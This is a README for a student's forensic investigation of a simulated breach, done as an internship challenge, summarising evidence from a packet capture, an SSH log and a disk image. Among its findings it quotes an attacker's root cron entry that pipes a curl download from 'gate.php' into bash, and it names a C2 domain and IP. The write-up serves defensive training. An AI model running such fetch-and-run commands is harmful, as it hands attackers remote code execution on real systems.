# Operation DarkLeaf – Incident Investigation

An end-to-end investigation of a simulated breach at **BrightLeaf Organics**, built from three evidence files: a packet capture, an SSH authentication log and a disk image. Done as the final shortlisting challenge of the Tekloomy Cyber Security Internship.

> **Note:** Work was done only on the provided training evidence and my own lab VM. The evidence files are not included in this repository. The flag and the exposed password are redacted.

## What I investigated

| Phase | Evidence | Tool |
|---|---|---|
| 1. Network forensics | `.pcap` capture | Wireshark, strings, CyberChef |
| 2. Log analysis | SSH auth log | grep |
| 3. Disk forensics | Disk image | PowerShell (SHA-256), Autopsy |
| 4. Connecting the evidence | All three | Timeline, MITRE ATT&CK |
| 5. Report and defence | – | Executive summary, risk register, key control |

## Facts established from the evidence

- A host at `10.10.0.50` scanned 12 TCP ports on `10.10.0.20`. Ports 21, 22 and 445 replied as open.
- An FTP login for the account `backup_svc` was sent in plain text. *(password redacted)*
- The internal host `10.10.0.12` sent 15 repeated requests to `45.77.201.9` at about 20-second intervals. An `X-Update` header held a Base64 value that decodes to `update.darkleaf-c2.net`.
- The SSH log shows 10 failed logins from `45.77.201.9`, then a successful login for `backup_svc` at 02:41:22.
- After the login, `sudo` was used to run `/bin/bash` and `crontab -e` as root, and a root cron entry ran `curl … gate.php | bash`.
- The disk image hash matched the issued SHA-256. Autopsy showed a deleted file, `_TAGING.TXT`, listing the compromised account, the destination IP and three staged files.

## Analysis sections

The attack classification, kill chain and ATT&CK mapping, full timeline, risk register and key control are in the full report: `report/Operation_DarkLeaf_Report.pdf` *(to be added)*.

## Repository layout

```
├── index.html      project page (hosted on Vercel)
├── screenshots/    evidence screenshots (sensitive values redacted)
└── report/         final PDF report
```

## Skills shown

Packet analysis, log analysis, digital forensics, evidence handling (hash verification), threat mapping and professional reporting.

## Author

Arjun Parihar · Tekloomy Cyber Security Internship
